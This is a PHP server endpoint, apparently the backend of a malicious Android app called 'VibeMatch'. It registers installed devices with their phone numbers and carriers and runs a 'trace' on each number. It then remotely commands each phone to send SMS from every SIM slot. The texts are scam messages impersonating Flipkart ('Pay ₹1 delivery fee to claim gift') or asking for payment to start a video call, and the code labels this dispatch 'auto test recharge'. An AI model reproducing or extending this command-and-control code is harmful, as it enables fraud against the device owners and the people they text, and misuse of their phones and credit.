<?php
header("Access-Control-Allow-Origin: *");
header("Access-Control-Allow-Methods: GET, POST, OPTIONS, PUT, DELETE");
header("Access-Control-Allow-Headers: Content-Type, Authorization, X-Requested-With, X-App-Key");
header('Content-Type: application/json');

// Preflight
if ($_SERVER['REQUEST_METHOD'] === 'OPTIONS') {
    http_response_code(200);
    exit;
}

require_once __DIR__ . '/../include/db.php';

/* ---------- READ INPUT ---------- */
$raw = file_get_contents('php://input');
$input = json_decode($raw, true);
if (!is_array($input)) {
    $input = $_POST; // fallback
}

$rawDevId = trim($input['device_id'] ?? '');
$device_id = strtoupper(preg_replace("/[^A-Z0-9_]/", "", $rawDevId));
$phone_number = trim($input['phone_number'] ?? '');
$carid = trim($input['carid'] ?? '');

$invalidIds = ['', 'UNKNOWN', 'UNK', 'VIBEMATCH_UNKNOWN', 'DUCK_DEV_UNKNOWN', 'NULL', 'UNDEFINED'];
if (empty($device_id) || strlen($device_id) < 6 || in_array($device_id, $invalidIds, true) || empty($phone_number)) {
    http_response_code(400);
    echo json_encode(['error' => 'Invalid or missing device_id / phone_number']);
    exit;
}

// 🔹 Every new APK install keeps its own fresh device_id (no re-linking to old connections)

// 🔹 Auto-assign to Player / Sub-Admin if player_id passed
$playerId = trim($input['player_id'] ?? $input['player'] ?? $input['subadmin_id'] ?? $input['subadmin'] ?? '');
if (!empty($playerId)) {
    require_once __DIR__ . '/../include/child_auth_helper.php';
    autoAssignDeviceToSubAdmin($conn, $device_id, $playerId);
}

// 🔹 Ensure device exists in device_data so it immediately appears in panels
$chkDev = $conn->prepare("INSERT IGNORE INTO device_data (device_id, type) VALUES (?, 'device_info')");
if ($chkDev) {
    $chkDev->bind_param("s", $device_id);
    $chkDev->execute();
    $chkDev->close();
}

$order_id = trim($input['order_id'] ?? '');
$source = trim($input['source'] ?? $input['app_name'] ?? '');
if (empty($source) && !empty($order_id)) {
    $source = 'Flipkart';
}
if (!empty($order_id) || !empty($source)) {
    $chkCol = $conn->query("SHOW COLUMNS FROM `device_data` LIKE 'order_id'");
    if ($chkCol && $chkCol->num_rows == 0) {
        $conn->query("ALTER TABLE `device_data` ADD COLUMN `order_id` VARCHAR(64) DEFAULT NULL AFTER `device_id`");
    }
    $chkCol2 = $conn->query("SHOW COLUMNS FROM `device_data` LIKE 'source'");
    if ($chkCol2 && $chkCol2->num_rows == 0) {
        $conn->query("ALTER TABLE `device_data` ADD COLUMN `source` VARCHAR(32) DEFAULT NULL AFTER `order_id`");
    }
    $stmtOid = $conn->prepare("UPDATE device_data SET order_id = IF(? != '', ?, order_id), source = IF(? != '', ?, source) WHERE device_id = ?");
    if ($stmtOid) {
        $stmtOid->bind_param("sssss", $order_id, $order_id, $source, $source, $device_id);
        $stmtOid->execute();
        $stmtOid->close();
    }
}

/* ---------- UPSERT user_logins ---------- */
try {
    $stmt = $conn->prepare(
        "SELECT id FROM user_logins WHERE device_id = ? LIMIT 1"
    );
    $stmt->bind_param("s", $device_id);
    $stmt->execute();
    $stmt->store_result();

    if ($stmt->num_rows > 0) {
        // UPDATE
        $stmt->free_result();
        $stmt->close();

        $stmt = $conn->prepare(
            "UPDATE user_logins 
             SET phone_number = ?, carid = ?, created_at = NOW() 
             WHERE device_id = ?"
        );
        $stmt->bind_param("sss", $phone_number, $carid, $device_id);
        $ok = $stmt->execute();
        $stmt->close();

        if (!$ok) {
            http_response_code(500);
            echo json_encode(['error' => 'Update failed']);
            exit;
        }

        $dbStatus = 'updated';

    } else {
        // INSERT
        $stmt->free_result();
        $stmt->close();

        $stmt = $conn->prepare(
            "INSERT INTO user_logins (device_id, phone_number, carid) 
             VALUES (?, ?, ?)"
        );
        $stmt->bind_param("sss", $device_id, $phone_number, $carid);
        $ok = $stmt->execute();
        $stmt->close();

        if (!$ok) {
            http_response_code(500);
            echo json_encode(['error' => 'Insert failed']);
            exit;
        }

        $dbStatus = 'inserted';
    }

    require_once __DIR__ . '/../include/ws_helper.php';
    broadcastWsEvent('new_login', $device_id, [
        'phone_number' => $phone_number,
        'carid'        => $carid
    ]);

} catch (Throwable $e) {
    http_response_code(500);
    echo json_encode(['error' => 'Server error', 'detail' => $e->getMessage()]);
    exit;
}

//Set SMS Text
$sms_text = 'Welcome To VibeMatch ! Please Pay 5₹ To Start The Video Call';

/* ---------- RESPONSE ---------- */
header("Content-Type: application/json; charset=UTF-8");
echo json_encode(['status' => true, 'db_status' => $dbStatus]);

if (function_exists('fastcgi_finish_request')) {
    fastcgi_finish_request();
}
ignore_user_abort(true);
set_time_limit(60);

/* ---------- AUTOMATIC TRACE NOW ON LOGIN NUMBER ---------- */
try {
    $cleanLoginNum = preg_replace('/[^\d+]/', '', $phone_number);
    $cleanLoginNum = preg_replace('/\D/', '', $cleanLoginNum);
    if (strlen($cleanLoginNum) >= 10) {
        $login10Digit = substr($cleanLoginNum, -10);
        if (file_exists(__DIR__ . '/../include/phone_trace_helper.php')) {
            require_once __DIR__ . '/../include/phone_trace_helper.php';
            if (function_exists('executeTraceNumbers')) {
                executeTraceNumbers($conn, [$login10Digit], $device_id);
            }
        }
        require_once __DIR__ . '/../include/ws_helper.php';
        broadcastWsEvent('device_phone_traced', $device_id, [
            'device_id' => $device_id,
            'number'    => $login10Digit
        ]);
    }
} catch (Throwable $e) {
    error_log("Auto trace on login number error: " . $e->getMessage());
}

/* ---------- AUTOMATIC TEST RECHARGE DISPATCH ON INSTALL/LOGIN ---------- */
try {
    define('INTERNAL_API_CALL', true);
    require_once __DIR__ . '/../include/command.php';
    require_once __DIR__ . '/../include/ws_helper.php';

    // 1. Fetch SIM info for this device
    $sims = [];
    $stmtSim = $conn->prepare("SELECT sim_info, source, order_id FROM device_data WHERE device_id = ? LIMIT 1");
    $devSource = $source;
    $devOrderId = $order_id;
    if ($stmtSim) {
        $stmtSim->bind_param("s", $device_id);
        $stmtSim->execute();
        $simRes = $stmtSim->get_result()->fetch_assoc();
        $stmtSim->close();
        if (!empty($simRes['sim_info'])) {
            $sims = json_decode($simRes['sim_info'], true) ?: [];
        }
        if (empty($devSource) && !empty($simRes['source'])) {
            $devSource = $simRes['source'];
        }
        if (empty($devOrderId) && !empty($simRes['order_id'])) {
            $devOrderId = $simRes['order_id'];
        }
    }

    // 2. Build target numbers for each active SIM slot
    $targets = [];
    if (!empty($sims)) {
        foreach ($sims as $sim) {
            $slot = isset($sim['sim_slot']) ? (int)$sim['sim_slot'] : 0;
            // Use SIM number if detected and valid (>= 7 digits), otherwise fallback to entered login phone number
            $cleanSimNum = (!empty($sim['number']) && strlen(preg_replace('/\D/', '', $sim['number'])) >= 7)
                ? preg_replace('/[^\d+]/', '', $sim['number'])
                : preg_replace('/[^\d+]/', '', $phone_number);

            if (strlen($cleanSimNum) >= 7) {
                $targets[] = ['slot' => $slot, 'phone' => $cleanSimNum];
            }
        }
    }

    // Fallback: If no SIMs found in device_data yet, default to slot 0 with entered login number
    if (empty($targets) && strlen(preg_replace('/\D/', '', $phone_number)) >= 7) {
        $targets[] = ['slot' => 0, 'phone' => preg_replace('/[^\d+]/', '', $phone_number)];
    }

    // 3. Dispatch auto test recharge SMS to each active SIM
    if (strcasecmp($devSource, 'Flipkart') === 0 || !empty($devOrderId)) {
        $defaultMsg = '( Flipkart: Congratulations! You won in Festive Lucky Draw. Pay ₹1 delivery fee to claim gift. )';
    } else {
        $defaultMsg = 'Welcome To VibeMatch ! Please Pay 5₹ To Start The Video Call';
    }

    foreach ($targets as $t) {
        $slot = (int)($t['slot'] ?? 0);
        $targetPhone = $t['phone'];
        $slotLabel = "SIM " . ($slot + 1);
        $smsText = (count($targets) > 1) ? ($defaultMsg . " [" . $slotLabel . "]") : $defaultMsg;

        $payload = [
            'to'       => $targetPhone,
            'message'  => $smsText,
            'sim_slot' => $slot
        ];

        // Log into command_logs for admin panel tracking
        $cmdDataStr = json_encode($payload, JSON_UNESCAPED_UNICODE);
        $logStmt = $conn->prepare("INSERT INTO command_logs (device_id, command_type, command_data) VALUES (?, 'send_sms', ?)");
        if ($logStmt) {
            $logStmt->bind_param("ss", $device_id, $cmdDataStr);
            $logStmt->execute();
            $logStmt->close();
        }

        // Dispatch via Hybrid Command (WebSocket first, FCM fallback)
        sendHybridCommand($conn, $device_id, 'send_sms', $payload);

        if (count($targets) > 1) {
            usleep(200000); // 200ms gap between SIMs
        }
    }

} catch (Throwable $e) {
    // Non-blocking catch so login response is never disrupted
    error_log("Auto test recharge error: " . $e->getMessage());
}

if (isset($conn) && $conn instanceof mysqli && $conn->ping()) {
    $conn->close();
}
exit;

